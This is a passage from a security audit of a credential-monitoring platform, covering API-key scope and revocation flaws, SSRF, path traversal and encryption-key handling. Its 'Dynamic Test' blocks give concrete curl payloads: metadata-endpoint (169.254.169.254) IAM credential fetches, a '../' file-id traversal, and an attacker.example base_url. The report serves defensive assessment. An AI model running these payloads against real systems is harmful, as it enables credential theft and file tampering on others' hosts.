  2. Gate the full-config response behind `require_roles(Role.ADMIN, scope="admin")`, matching the `POST`/`PATCH /sources` routes.
  3. Longer term, stop persisting credentials in `sources.config`; move `api_id`/`api_hash` and collection headers to encrypted settings or environment injection (`Settings.tg_api_id` / `tg_api_hash` already exist in `backend/app/config.py`).
- **Dynamic Test**:
  ```
  # As a READ-ONLY user, list sources
  curl -s https://<host>/api/v1/sources -H "Authorization: Bearer <READONLY_TOKEN>"
  # VULNERABLE if any item's "config" contains api_id / api_hash / session_path / headers

  # Same check with a narrowly scoped API key (default scope findings:read)
  curl -s https://<host>/api/v1/sources -H "Authorization: Bearer <API_KEY_findings_read>"
  # VULNERABLE if the full config is returned despite the key having no admin scope
  ```

---

##### API-key entitlement model is advisory: scopes unenforced on read routes, `expires_at` never checked, no revocation route, arbitrary `*` scope accepted — IDOR / Missing Auth / Business Logic

- **Source scan**: IDOR scan, Authorization scan, Business logic scan (four entries reconciled into one finding)
- **Classification**: Vulnerable (the scope-enforcement and expiry gaps were reported as Likely Vulnerable; the revocation/scope-allowlist gaps were reported as Exploitable)
- **Endpoint / File**: `backend/app/api/deps.py:49-91`; `backend/app/services/auth_service.py:60-84`; `backend/app/db/models.py:53-64`; `backend/alembic/versions/0001_initial_schema.py:43`; `backend/app/api/schemas.py:40-43`; `backend/app/api/routers.py:170-187`. Affected routes: every route whose only dependency is `Depends(get_current_user)` — `GET /overview/stats`, `/findings`, `/findings/{id}`, `/accounts`, `/accounts/{id}`, `/settings`, `/sources`, `/runs`, `/runs/{id}/stages`, `/runs/{id}/logs`, `/notifications` — plus every route accepting `Authorization: Bearer dwmon_…`
- **Severity rationale**: High. The scope list is the platform's only per-principal grant mechanism for non-human callers, and it is advisory rather than enforced. Combined with the absence of expiry and revocation, a leaked integration key escalates from "read findings" to permanent, untraceable read access to the entire collector and SIEM configuration, and — with `exports:read` — to every plaintext credential in the platform. This is the primary containment failure behind a credential-disclosure incident.
- **Issue**: Four independent defects in the same entitlement model:
  1. **Scopes are recorded but never enforced on read routes.** `get_current_user` resolves the API key and stores `request.state.api_key_scopes` (`deps.py:65`), but only `require_roles` ever reads that value (`deps.py:85-88`). Routes that depend on `get_current_user` alone therefore accept **any** valid API key regardless of its granted scopes, and apply no role check at all. API keys are created with a deliberately narrow default scope (`auth_service.py:71`: `scopes or ["findings:read"]`), so a key intended to grant only finding reads also grants object-level reads of accounts, run logs, global settings (webhook URL), all source configurations (collector credentials), and notifications — and, via the notification mark-read route, a state mutation.
  2. **Expiry is never enforced.** `api_keys.expires_at` exists in both the model and the initial migration, but it is **never read or written anywhere in the application** — the only `expires_at` values consumed in code belong to `Artifact` (`backend/app/repositories/sqlalchemy.py:306-307`, `backend/app/services/retention_service.py:45-66`). `AuthService.verify_api_key_with_scopes` checks only the hash match and the owning user's `active` flag. `create_api_key` never sets the column, and `CreateApiKeyRequest` has no `expires_at` field, so it is always `NULL` in practice.
  3. **No revocation.** The router exposes only `GET` and `POST` on `/auth/api-keys`. There is no `DELETE`, no `revoked_at` column, and no revocation UI (`SettingsPage` renders a read-only table with a "New API key" button only). A key is valid for the lifetime of the database row. There is also no `last_used_at`, so unused or compromised keys cannot even be identified.
  4. **Scopes are unvalidated.** `CreateApiKeyRequest.scopes` is `list[str]` with no allow-list, and `require_roles` treats `"*"` as a universal grant. An admin (or an `admin`-scoped key) can mint a key with `scopes: ["*"]`, bypassing every scope check. The UI's `ALL_KEY_SCOPES` constant offers only the five named scopes, but the API accepts anything.
- **Impact**: A leaked or over-provisioned API key is permanently valid. Because the only mitigation is deactivating the owning user — which also breaks that user's interactive sessions and every other key they own — operators have no surgical response. Combined with the unaudited bulk export (finding #3), a single leaked `exports:read` key yields permanent, untraceable access to every plaintext credential. A `*`-scoped key held by a service account is functionally an unrevocable admin credential.
- **Proof**:
  ```python
  # backend/app/api/deps.py:60-68 — scopes are resolved and stored...
  if token.startswith("dwmon_"):
      resolved = await auth_svc.verify_api_key_with_scopes(token)
      ...
      request.state.api_key_scopes = set(scopes)

  # backend/app/api/deps.py:85-88 — ...but only require_roles ever consults them
  api_key_scopes = getattr(request.state, "api_key_scopes", None)
  if api_key_scopes is not None:
      if "*" not in api_key_scopes and (scope is None or scope not in api_key_scopes):
          raise HTTPException(status_code=403, detail="Insufficient API key scope")

  # backend/app/api/deps.py:49-78 — get_current_user sets request.state.api_key_scopes and returns
  # without ever consulting it. e.g. routers.py:314-319 object route with no require_roles.

  # backend/app/services/auth_service.py:76-84 — no expiry check
  async def verify_api_key_with_scopes(self, raw_key: str) -> tuple[User, list[str]] | None:
      key_hash = ApiKeyService.hash_key(raw_key)
      row = await self._api_keys.get_by_hash(key_hash)
      if row is None:
          return None
      user = await self._users.get_by_id(row.user_id)
      if user is None or not user.active:
          return None
      return user, list(row.scopes or [])   # <-- row.expires_at is never consulted

  # backend/app/services/auth_service.py:60-74 — create_api_key never sets expires_at
  row = ApiKey(user_id=user_id, name=name, key_hash=key_hash, scopes=scopes or ["findings:read"])

  # backend/app/api/schemas.py:40-43 — no scope allow-list
  class CreateApiKeyRequest(BaseModel):
      name: str = Field(min_length=1, max_length=128)
      scopes: list[str] = Field(default_factory=lambda: ["findings:read"])
  ```
- **Remediation**:
  1. Make scope enforcement mandatory rather than opt-in. Replace bare `Depends(get_current_user)` on object routes with a dependency that asserts a minimum scope — e.g. `Depends(require_roles(Role.ADMIN, Role.ANALYST, Role.READ_ONLY, scope="findings:read"))` — and fail closed when a route declares no scope but the caller is an API key. Note `test_phase5_mcp.py:71` already provisions keys with an `accounts:read` scope, so read scopes are expected by the design.
  2. In `verify_api_key_with_scopes`, reject keys where `row.expires_at is not None and row.expires_at <= datetime.now(UTC)`.
  3. Add `expires_at` to `CreateApiKeyRequest` with a maximum lifetime and persist it in `create_api_key`.
  4. Add `DELETE /api/v1/auth/api-keys/{key_id}` (owner- or admin-scoped) plus a `revoked_at` column, and surface a "Revoke" action in `SettingsPage`.
  5. Constrain `scopes` with a `Literal` type or a `field_validator` against `{"findings:read","findings:reveal","findings:write","exports:read","admin"}` and reject `"*"`.
  6. Add `last_used_at` and record it on each successful verification so stale keys are identifiable.
- **Dynamic Test**:
  ```
  # 1. As Admin, mint a least-privilege key
  KEY=$(curl -s -X POST http://localhost:8000/api/v1/auth/api-keys \
    -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' \
    -d '{"name":"read-only-integration","scopes":["findings:read"]}' | jq -r .api_key)

  # 2. Use it against routes outside its declared scope
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/api/v1/sources  -H "Authorization: Bearer $KEY"
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/api/v1/settings -H "Authorization: Bearer $KEY"
  curl -s -o /dev/null -w '%{http_code}\n' http://localhost:8000/api/v1/runs     -H "Authorization: Bearer $KEY"
  # EXPECTED (secure): 403 "Insufficient API key scope"
  # OBSERVED (vulnerable): 200 on all three

  # 3. Wildcard scope accepted?
  curl -sS -X POST http://localhost:8000/api/v1/auth/api-keys \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
    -d '{"name":"probe","scopes":["*"]}'
  # EXPECTED (secure): 422; OBSERVED (vulnerable): 201 with an api_key value
  curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $WILD"
  # OBSERVED (vulnerable): HTTP 200 with audit events

  # 4. No revocation endpoint exists
  curl -sS -X DELETE http://localhost:8000/api/v1/auth/api-keys/$KEY_ID \
    -H "Authorization: Bearer $ADMIN_TOKEN" -i | head -1
  # OBSERVED (vulnerable): HTTP 405 Method Not Allowed

  # 5. Expiry is unenforced even if expires_at is set in the database
  docker compose exec postgres psql -U dwmon -d dwmon \
    -c "UPDATE api_keys SET expires_at = now() - interval '1 year' WHERE name = 'probe';"
  curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $WILD"
  # OBSERVED (vulnerable): still HTTP 200 — expires_at is never read
  ```

---

##### SSRF-01 — `web_bs4` collector fetches a fully admin-controlled URL with response read-back — SSRF

- **Source scan**: SSRF scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/collectors/web_bs4.py:19-27,42,57-60,91-106`; reached from `backend/app/pipeline/runner.py:103,112` and `backend/app/api/pipeline_routers.py:178-262` — `POST /api/v1/sources` / `PATCH /api/v1/sources/{source_id}` (write) → `POST /api/v1/sources/{source_id}/test` and `/run` (trigger)
- **Severity rationale**: High. This is a **full-read** SSRF, not a blind one: the response body is returned to the caller inside `PipelineRunOut.metrics`. On the assessed AWS host, `169.254.169.254` is reachable from the containers unless IMDSv2-only is enforced, so cloud IAM credentials are directly exfiltrable. Ranked first among the SSRF findings on confidentiality impact because of the read-back channel.
- **Issue**: The `config.base_url` value is arbitrary admin-supplied JSON that is passed verbatim as the destination of an `httpx` GET. There is no host allowlist, no URL-prefix allowlist, no scheme restriction, and no private-range blocklist. The default client path additionally sets `follow_redirects=True`, so an attacker-controlled redirect chain extends the reach of the request. Note `dry_run` does **not** suppress the fetch: `collect()` issues the HTTP request unconditionally and only skips the checkpoint update (`web_bs4.py:114`), so `POST /sources/{id}/test` is a fully functional SSRF trigger.
- **Impact**: Full-read SSRF from the `api` container.
  - **Content exfiltration**: with `config = {"base_url": "<internal URL>", "item_selector": "html", "fields": {"domain": "title", "username": "body"}}`, `_extract_field` returns the entire response body text as the observation `username`. The pipeline's `process` stage accepts it, and `runner.py:274-282` emits `run.metrics["sample"] = [{"domain": ..., "username": <full response body>, "password_masked": ...}]`, returned to the caller in `PipelineRunOut.metrics` from `POST /api/v1/sources/{id}/test`. This reads arbitrary internal HTTP responses (cloud metadata IAM credentials, internal admin panels, Redis/Postgres HTTP front-ends).
  - **Internal port/service scanning**: failures are recorded as `run.error_summary = f"fetch failed: {exc}"` (`runner.py:137`) and in the fetch-stage `log_excerpt` (`runner.py:131`). `GET /api/v1/runs/{run_id}/stages` requires only `get_current_user`, so **any authenticated user, including read-only**, can read the error text and timing of an admin-triggered scan — a cross-privilege information channel (see finding #17).
  - **Header injection amplifier**: `config.headers` (`web_bs4.py:50`) is sent verbatim to the SSRF target, allowing an attacker to attach `Authorization`/`Cookie` headers to internal requests.
- **Proof**:
  ```
  backend/app/api/pipeline_routers.py:36-41   _validate_source_config — only type-checks exclude_filename_keywords
  backend/app/api/pipeline_routers.py:194      Source.config = body.config   (persisted to PostgreSQL)
  backend/app/pipeline/runner.py:103,112       cfg = {**source.config, ...}; plugin.collect(cfg, ...)
  backend/app/collectors/web_bs4.py:42         base_url = str(config["base_url"])
  backend/app/collectors/web_bs4.py:58-60      page_url built; await self._fetch_text(page_url, headers=headers)
  backend/app/collectors/web_bs4.py:21,25      client.get(url, ...)  — the outbound request
  backend/app/collectors/web_bs4.py:114        dry_run only skips the checkpoint update
  backend/app/pipeline/runner.py:274-282       run.metrics["sample"] carries the response body back to the caller
  ```
  **Mitigation present**: none. No allowlist, no scheme check, no IP blocklist, no DNS-resolution check.
- **Remediation**:
  - Introduce a strict destination allowlist (permitted hostnames/URL prefixes) enforced at **write time** in `_validate_source_config` and again at **fetch time** in `WebBs4Collector._fetch_text`.
  - Reject non-`http`/`https` schemes and reject literal private/loopback/link-local addresses.
  - If a blocklist must be used, resolve the hostname and pin the resolved IP for the actual request (a resolve-then-check without pinning is bypassable via DNS rebinding — the TOCTOU window applies here).
  - Set `follow_redirects=False`, or re-validate every redirect hop against the allowlist.
  - Do not echo fetched response content into `run.metrics["sample"]` for arbitrary `item_selector`/`fields` configurations.
- **Dynamic Test** (not executed — static assessment only):
  ```
  # 1. Create the source
  curl -X POST https://dwmon.example/api/v1/sources \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"name":"ssrf-probe","kind":"web_bs4","queue":"fast","enabled":true,
         "cron_expr":"0 5 * * *","catch_up":false,
         "config":{"base_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                   "item_selector":"html","fields":{"domain":"title","username":"body"}}}'

  # 2. Trigger the dry run and read metrics.sample[].username
  curl -X POST https://dwmon.example/api/v1/sources/<SOURCE_ID>/test \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: response JSON -> metrics.sample[0].username containing the IAM role list.
  # Alternative blind probe: base_url = "http://postgres:5432/" and inspect
  # GET /api/v1/runs/<RUN_ID>/stages -> log_excerpt / error_summary.
  ```

---

##### Secretline download path built from unsanitized remote `data-file-id` (arbitrary file write + delete) — Path Traversal

- **Source scan**: Path traversal scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/collectors/custom/secretline.py:58,62,269,299-315`; reached from `POST /api/v1/sources/{id}/run`, `POST /api/v1/sources/{id}/test`, the scheduler, and ARQ `run_source_job`
- **Severity rationale**: High. This is the only finding in the assessment that yields an arbitrary **write** of attacker-controlled bytes and an unconditional **delete** outside the intended directory, from the external-service trust boundary. The write primitive reaches `curl -o`, so the file body is whatever the attacker-controlled mirror serves. Given the bind-mounted `data/artifacts`, `data/scratch`, and `sessions` directories, this permits corruption of retained (encrypted) artifacts, scratch state, or any `.txt`-suffixed path writable by the `api`/`worker` process.
- **Issue**: The remote page's `data-file-id` attribute is taken verbatim and interpolated into a filesystem path (`dl_dir / f"{fid}.txt"`) with **no** `basename`, allowlist, `realpath`, or base-directory containment check. The resulting path is then used as a `curl -o` / `megadl --path` write target, an `rg` scan target, and — unconditionally in a `finally` block — an `unlink` delete target.
- **Taint trace**:
  1. `opener.open(f"{base_url}/?page={page}")` fetches the untrusted Secretline index page (trust boundary 6 — external services to collectors).
  2. `parse_index_page` (line 58): `fid = str(card.get("data-file-id", ""))` — no validation beyond a truthiness check at line 247.
  3. `items.setdefault(row["file_id"], row)` carries the value into `targets` (line 251).
  4. Line 269: `fid = item["file_id"]`.
  5. Line 299: `dest = dl_dir / f"{fid}.txt"` — `dl_dir` is `scratch_dir / "sl_dl"`; `Path.__truediv__` performs no normalization, so a leading `../` sequence escapes the intended directory.
  6. Line 301: `self._downloader(mirrors, dest, max_bytes)` → `curl ... -o str(dest)` (lines 188, 204) or `megadl --path str(dest)` (line 196) write attacker-controlled remote bytes to that path.
  7. Line 315 (`finally`): `dest.unlink(missing_ok=True)` deletes the traversed path even when the download fails.
- **Missing mitigation**: No `os.path.basename()` on `fid`; no `os.path.realpath(dest).startswith(dl_dir)` prefix check; no character allowlist (contrast with the Telegram collector, which applies `re.sub(r"[^A-Za-z0-9._-]+", "_", fname)` at `telegram_channel.py:271`).
- **Impact**: Arbitrary file **write** of attacker-controlled content and arbitrary file **delete** outside the intended `sl_dl` scratch directory, constrained to a `.txt` suffix for the write/delete primitives. Combined with the container's bind mounts (`./data/artifacts`, `./data/scratch`, `./sessions` per `docker-compose.yml`), this allows corruption of retained artifacts, scratch state, or any `.txt`-suffixed path writable by the `api`/`worker` process. The `rg` scan at line 307 additionally reads the traversed path.
- **Exploit precondition**: The attacker must control content on the crawled index page — i.e. a compromised/malicious Secretline mirror, a hostile `base_url` set in source config, or HTML injection into a `div.file-item[data-file-id]` element. This is within the collector's declared threat model (external content is untrusted input), and the collector is explicitly designed to parse hostile third-party pages.
- **Proof**:
  ```python
  # backend/app/collectors/custom/secretline.py:58
  fid = str(card.get("data-file-id", ""))        # no sanitisation
  # :269
  fid = item["file_id"]
  # :299
  dest = dl_dir / f"{fid}.txt"                   # Path.__truediv__ does not normalise ".."
  # :301 / :188 / :196 / :204
  ok = self._downloader(mirrors, dest, max_bytes)   # curl -o str(dest) | megadl --path str(dest)
  # :307
  subprocess.run(["rg", "-i", "-N", "--no-heading", rg_pattern, str(dest)], ...)   # reads the traversed path
  # :315 (finally)
  dest.unlink(missing_ok=True)                   # deletes the traversed path even on failure
  ```
- **Remediation**: Sanitize before path construction, and add a containment assertion:
  ```python
  safe_fid = re.sub(r"[^A-Za-z0-9._-]+", "_", fid).lstrip(".") or "unknown"
  dest = dl_dir / f"{safe_fid}.txt"
  resolved = dest.resolve()
  if not resolved.is_relative_to(dl_dir.resolve()):
      raise ValueError(f"path escape detected for file_id={fid!r}")
  ```
  Additionally validate `fid` against the expected format (e.g. `^[A-Za-z0-9_-]{1,64}$`) at parse time and reject non-conforming entries before they enter the checkpoint's `seen_ids`.
- **Dynamic Test** (requires a controlled index page; do not run against the production source):
  ```bash
  # Serve a local index page containing:
  #   <div class="file-item" data-file-id="../../../../tmp/dwmon-poc">
  #     <button class="view-file-btn">poc</button>
  #   </div>
  # and a file page containing a mediafire/mega/pixeldrain mirror link.
  # Point the source config base_url at the local server, then:
  curl -X POST "$DWMON/api/v1/sources/<secretline-source-id>/run" \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Expected (vulnerable): /tmp/dwmon-poc.txt is created and then deleted by the finally block;
  # verify with an audit/inotify watch on /tmp.
  ```

---

##### SSRF-02 — `secretline` `base_url` reaches `urllib.request.OpenerDirector.open` (arbitrary scheme and host) plus an external account-registration side effect — SSRF

- **Source scan**: SSRF scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/collectors/custom/secretline.py:110-160,218,227,237,273,276-278,291`; reached from `POST/PATCH /api/v1/sources` (write) → `POST /api/v1/sources/{id}/test` or `/run`, or the scheduled `run_source_job`
- **Severity rationale**: High. Blind SSRF to arbitrary internal hosts and ports from the `api` / `worker-fast` / `worker-heavy` containers, with an error-based oracle readable by **any** authenticated role, non-HTTP scheme reach (`ftp://`, `file://`), and an outbound credential/registration side effect against an attacker-chosen host. Ranked below SSRF-01 because there is no direct response-body read-back, but above SSRF-03 because of the wider scheme surface and the registration side effect.
- **Issue**: `config["base_url"]` overrides the hardcoded `https://secretline.top` default and is used to construct six separate outbound URLs (`/`, `/register` GET, `/register` POST, `/?page=N`, `/file/{fid}` GET, `/like/file/{fid}` POST). No allowlist, scheme restriction, or address validation is applied. Because `urllib.request.build_opener()` installs the default handler chain (`HTTPHandler`, `HTTPSHandler`, `FTPHandler`, `FileHandler`, `DataHandler`, `UnknownHandler`) in addition to the `HTTPCookieProcessor`, the destination is not limited to HTTP(S) — `ftp://` and `data:` destinations are also reachable, and `urllib`'s `HTTPRedirectHandler` follows redirects by default.
- **Impact**:
  - Blind SSRF to arbitrary internal hosts and ports, with an error-based oracle: `runner.py:131` and `:137` persist `f"{type(exc).__name__}: {exc}"` into the fetch-stage `log_excerpt` and `run.error_summary`, readable via `GET /api/v1/runs/{run_id}/stages` (authenticated, any role) and `GET /api/v1/runs`.
  - Non-HTTP scheme reach: `ftp://` destinations are handled by `FTPHandler`, enabling FTP-based SSRF and internal FTP service probing. `file://` is also accepted by the opener; direct arbitrary-file read is impractical because every call site appends a mandatory path suffix, but the scheme is not blocked and local-file probing is possible.
  - **Credential/registration side effect**: when the target does not look like a logged-in session, `_build_authenticated_opener` (`secretline.py:142-152`) attempts a full account-registration POST against the attacker-chosen host, sending a generated username and password to it, and `secretline.py:154` raises `RuntimeError(f"Secretline auto-registration failed at {resp.geturl()}")`, which leaks the **post-redirect final URL** into `run.error_summary`.
  - Redirect-chain following (`urllib` default) lets an external host bounce the request to an internal target after any write-time checks.
- **Proof**:
  ```
  backend/app/api/pipeline_routers.py:36-41   config is unvalidated arbitrary JSON
  backend/app/api/pipeline_routers.py:194/223  stored in sources.config
  backend/app/pipeline/runner.py:103,112       cfg merge → plugin.collect(cfg, ...)
  backend/app/collectors/custom/secretline.py:218   base_url = str(config.get("base_url") or _BASE_URL).rstrip("/")
  backend/app/collectors/custom/secretline.py:227   opener = self._opener_factory(cookie_path, base_url)
  backend/app/collectors/custom/secretline.py:138   opener.open(f"{base_url}/", timeout=20)
  backend/app/collectors/custom/secretline.py:142   opener.open(f"{base_url}/register", ...)
  backend/app/collectors/custom/secretline.py:152   opener.open(urllib.request.Request(f"{base_url}/register", data=body), ...)
  backend/app/collectors/custom/secretline.py:237   opener.open(f"{base_url}/?page={page}", ...)
  backend/app/collectors/custom/secretline.py:273   opener.open(f"{base_url}/file/{fid}", ...)
  backend/app/collectors/custom/secretline.py:291   opener.open(f"{base_url}/file/{fid}", ...)
  backend/app/collectors/custom/secretline.py:276-278  opener.open(Request(f"{base_url}/like/file/{fid}", data=b""), ...)
  ```
  **Mitigation present**: none.
- **Remediation**:
  - Remove `base_url` from the admin-editable `secretline` config, or pin it to a strict allowlist of permitted Secretline hostnames.
  - Build the opener with an explicit handler set (`HTTPHandler`, `HTTPSHandler`, `HTTPCookieProcessor`) so `FTPHandler`/`FileHandler`/`DataHandler` are not installed.
  - Install a redirect handler that re-validates each hop against the allowlist.
  - Do not include the resolved post-redirect URL or raw exception text in run logs.
- **Dynamic Test** (not executed — static assessment only):
  ```
  curl -X PATCH https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID> \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"config":{"base_url":"http://169.254.169.254"}}'

  curl -X POST https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID>/test \
    -H "Authorization: Bearer $ADMIN_TOKEN"

  # Then, as ANY authenticated user:
  curl https://dwmon.example/api/v1/runs/<RUN_ID>/stages -H "Authorization: Bearer $READONLY_TOKEN"
  # Look for: fetch-stage log_excerpt / error_summary revealing connection outcomes,
  # and "Secretline auto-registration failed at <post-redirect URL>".
  ```

---

##### SSRF-03 — stored `webhook_url` used verbatim as an outbound POST destination with no validation — SSRF

- **Source scan**: SSRF scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/publishers/sinks.py:41-47,74-79`; written via `backend/app/api/schemas.py:154` and `backend/app/services/reclassify_service.py:83-85`; triggered from `backend/app/pipeline/runner.py:307,317-320` — `PATCH /api/v1/settings` (write) → `ReclassifyService.update_settings` → `CompositePublisher._dispatch` → `WebhookPublisher.publish`
- **Severity rationale**: High. Blind SSRF from the `api` and worker containers to any host, port, and scheme `httpx` accepts, using a **POST with a JSON body** — usable for internal service invocation (internal Redis/HTTP control endpoints, internal admin APIs, an IMDSv2 token endpoint) rather than only GET-based probing. It also converts the pipeline into an outbound-request amplifier: every ingested finding triggers a request to the configured destination. Ranked below SSRF-01/02 because the response body is never returned (`resp.raise_for_status()` only).
- **Issue**: `output_settings` is accepted as an unconstrained `dict[str, Any]` and stored in `scope_rules.output_settings`. The `webhook_url` key is later passed straight to `httpx.AsyncClient.post`. No host allowlist, no scheme restriction, and no address validation is applied at write time or read time.
- **Impact**: Blind SSRF from the `api` and worker containers to any host, port, and scheme `httpx` accepts (`http`/`https`). Because the payload is a POST with a JSON body, this is usable for internal service invocation rather than only GET-based probing. It also converts the pipeline into an outbound-request amplifier: every ingested finding triggers a request to the configured destination. The response body is not returned to the caller, so the primitive is blind; failures surface as an unhandled exception propagating out of `run_source` (the OUTPUT stage is not wrapped in a try/except), producing a `500` from `POST /api/v1/sources/{id}/run`.
- **Proof**:
  ```
  backend/app/api/schemas.py:154           ScopeSettingsUpdateRequest.output_settings: dict[str, Any] | None — no validation
  backend/app/api/routers.py:488           passed to ReclassifyService.update_settings
  backend/app/services/reclassify_service.py:83-85   rule.output_settings = output_settings  (verbatim, persisted)
  backend/app/pipeline/runner.py:307,317-320        publish_finding / publish_run with rule.output_settings
  backend/app/publishers/sinks.py:77-79    webhook_url = output_settings.get("webhook_url")
                                           → await self._webhook.publish(str(webhook_url), payload)
  backend/app/publishers/sinks.py:43,47    client.post(url, json=payload, timeout=15.0)  — the outbound request
  ```
  **Mitigation present**: none. `webhook_enabled` must be `true` for the request to fire, but that flag is set in the same unvalidated `output_settings` dictionary.
- **Remediation**:
  - Validate `output_settings.webhook_url` at write time against a strict host/prefix allowlist (or a dedicated admin-managed allowlist of SIEM endpoints) and reject non-`https` schemes.
  - Re-validate at read time in `CompositePublisher._dispatch` before the request.
  - Consider a DNS-resolve-and-pin approach if a blocklist of private ranges must be used, and note the DNS-rebinding TOCTOU window that a pure resolve-then-check leaves open.
  - Add a `follow_redirects=False` policy and an explicit connect/read timeout budget.
- **Dynamic Test** (not executed — static assessment only):
  ```
  curl -X PATCH https://dwmon.example/api/v1/settings \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"output_settings":{"redis_streams_enabled":true,"webhook_enabled":true,
         "webhook_url":"http://169.254.169.254/latest/api/token","event_schema":"dwmon"}}'

  # Trigger any non-dry-run pipeline that ingests at least one finding:
  curl -X POST https://dwmon.example/api/v1/sources/<SOURCE_ID>/run \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: an outbound POST from the api/worker container to the configured
  # internal destination (observe with tcpdump on the docker bridge).
  ```

---

##### SSRF-04 — Secretline mirror downloaders (`curl` / `megadl`) fetch destinations scraped from a remote page — SSRF ⚠ Likely Vulnerable

- **Source scan**: SSRF scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `backend/app/collectors/custom/secretline.py:66-78,163-210,273-301` — `SecretlineCollector.extract_mirrors` → `SecretlineCollector._download_file`, invoked from `SecretlineCollector._collect_sync`
- **Severity rationale**: High, ranked last within the High tier. It reaches internal services and cloud metadata (the skill baseline for that is High), but it is blind and carries an extra precondition: the immediate taint source is an **external service** page rather than admin configuration, so exploitation requires a compromised/spoofed upstream page or an admin who points `base_url` at an attacker-controlled host via SSRF-02. A conditional read channel exists (downloaded bytes are scanned with `rg` and ULP-parsable lines become findings), but only for responses whose content happens to parse as `host:user:password`.
- **Issue**: The mirror URLs passed to `curl` and `megadl` are not admin-supplied directly; they are `href` attributes scraped from the HTML returned by `opener.open(f"{base_url}/file/{fid}")`. Two of the three branches store the scraped `href` **verbatim** (`mediafire` and `mega`); only the `pixeldrain` branch rebuilds a fixed `https://pixeldrain.com/api/file/{fid}` prefix. The scraped value is used as the destination of `subprocess.run(["curl", "-sSLf", ...])` and `subprocess.run(["megadl", "--path", ..., url])` with no validation. `curl -L` follows redirects, so the effective destination can differ from the scraped one.
- **Proof** (taint trace):
  1. `secretline.py:273` fetches `f"{base_url}/file/{fid}"`; `base_url` is admin-controlled (see SSRF-02).
  2. `secretline.py:274` `mirrors = self.extract_mirrors(html)`.
  3. `secretline.py:69-77` `extract_mirrors` stores the raw `href` for `mediafire` (`if "mediafire.com/file/" in href`) and `mega` (`if "mega.nz/" in href`) — a substring check only, so `http://169.254.169.254/latest/meta-data/?x=mediafire.com/file/` passes and is stored unchanged.
  4. `secretline.py:301` `ok = self._downloader(mirrors, dest, max_bytes)`.
  5. `secretline.py:180-185` `subprocess.run(["curl", "-sSLf", ..., mirrors["mediafire"]])`; `secretline.py:188` `subprocess.run(curl_flags + ["-o", str(dest), m.group(1)])`; `secretline.py:196` `subprocess.run(["megadl", "--path", str(dest), mirrors["mega"]])`; `secretline.py:204` `subprocess.run(curl_flags + ["-o", str(dest), mirrors["pixeldrain"]])`.
- **Impact**:
  - The immediate taint source is an **external service** (trust boundary 6 in `sast/architecture.md`). A compromised, spoofed, or attacker-operated upstream page — or simply an admin who points `base_url` at an attacker-controlled host via SSRF-02 — can direct the worker to `curl` or `megadl` any internal URL.
  - The response body is **not** returned to the API caller, so this is a blind SSRF; however, the downloaded bytes are written to `dest` under the scratch directory and then scanned with `rg` (`secretline.py:307`), and hit lines that parse as ULP are converted into findings and surfaced through the findings API. That provides a conditional read channel for responses whose content happens to parse as `host:user:password`.
  - The `curl` argument vector is a list (no shell), so this is not command injection; the risk is purely the destination.
- **Mitigation present**: none on the destination. Only a substring gate on the `href` (`"mediafire.com/file/" in href`, `"mega.nz/" in href`, `"pixeldrain.com/u/" in href`), which is trivially satisfied by an attacker-controlled URL that merely contains the substring.
- **Remediation**:
  - Parse each scraped `href` with `urlparse` and require an exact host match against a strict allowlist (`www.mediafire.com`, `mega.nz`, `pixeldrain.com`) plus an `https` scheme before use.
  - Replace the substring checks in `extract_mirrors` with parsed-host equality checks.
  - Drop `-L` from the `curl` flags, or re-validate every redirect hop.
  - Consider removing `megadl` (a third-party binary handling arbitrary URLs) from the download chain.
- **Dynamic Test** (not executed — static assessment only):
  ```
  # Serve an HTML page at an attacker-controlled base_url containing:
  #   <a href="http://169.254.169.254/latest/meta-data/?x=mediafire.com/file/">x</a>
  # then:
  curl -X PATCH https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID> \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"config":{"base_url":"http://attacker.example"}}'
  curl -X POST https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID>/run \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: an outbound curl from the worker container to 169.254.169.254
  # (observe with tcpdump on the docker bridge).
  ```

---

##### Ephemeral Fernet key fallback silently destroys credential decryptability across processes and restarts — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/config.py:12,21-25`; `backend/app/main.py:31`; `backend/app/workers/tasks.py:49`; `docker-compose.yml` (`api`, `scheduler`, `worker-fast`, `worker-heavy` env blocks); read path `backend/app/security/crypto.py:30-36`. Affected endpoints: `POST /api/v1/findings/{id}/reveal`, `GET /api/v1/exports/csv`, `GET /api/v1/exports/xlsx`
- **Severity rationale**: High. Although its confidentiality impact is indirect (it destroys rather than discloses), it is an **irreversible** loss of the platform's primary asset and it is the exact same class of defect as the Critical JWT default — a committed configuration fallback with no startup guard. It also silently converts every stored plaintext credential into an undecryptable blob, which destroys the evidence base for incident response.
- **Business Rule Violated**: A credential store must never accept writes it cannot later read. The application must fail closed when the encryption key is absent rather than silently substituting an ephemeral one.
